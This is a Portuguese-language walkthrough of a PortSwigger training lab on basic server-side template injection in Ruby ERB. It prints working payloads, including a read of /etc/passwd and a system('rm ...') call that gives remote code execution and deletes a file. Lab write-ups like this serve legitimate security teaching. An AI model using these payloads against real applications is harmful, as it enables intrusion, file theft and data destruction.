# Lab 01 — Basic server-side template injection

**Nível:** Apprentice
**URL:** https://portswigger.net/web-security/server-side-template-injection/exploiting/lab-server-side-template-injection-basic
**Categoria:** SSTI

## Objetivo
Identificar que o parâmetro `message` usa ERB (Ruby) e executar RCE para deletar o arquivo `/home/carlos/morale.txt`.

## Vulnerabilidade
O parâmetro `message` na URL é concatenado diretamente no template ERB, em vez de ser passado como variável segura. O motor de template processa o input como código ERB, permitindo execução de expressões Ruby arbitrárias.

## Passos para resolver
1. Navegar para uma URL com o parâmetro `message` (ex.: página de erro personalizada).
2. Testar a detecção com `<%= 7*7 %>` — se retornar `49`, é ERB.
3. Usar o payload final para deletar o arquivo alvo.

## Payload

**Detecção:**
```
?message=<%= 7*7 %>
```
Retorna `49` — confirma ERB.

**Exploração — listar diretório:**
```
?message=<%= Dir.entries('/') %>
```

**Exploração — ler arquivo:**
```
?message=<%= File.read('/etc/passwd') %>
```

**Payload final — RCE para deletar arquivo:**
```
?message=<%= system('rm /home/carlos/morale.txt') %>
```

## Por que funciona
Em ERB, `<%= expressão %>` executa a expressão Ruby e imprime o resultado na página. Quando o input do usuário é concatenado no template sem escape, o motor interpreta qualquer tag ERB presente no valor. `system()` em Ruby executa comandos de sistema operacional. Como o servidor web roda como um usuário com acesso ao home de carlos, o `rm` é executado com sucesso.
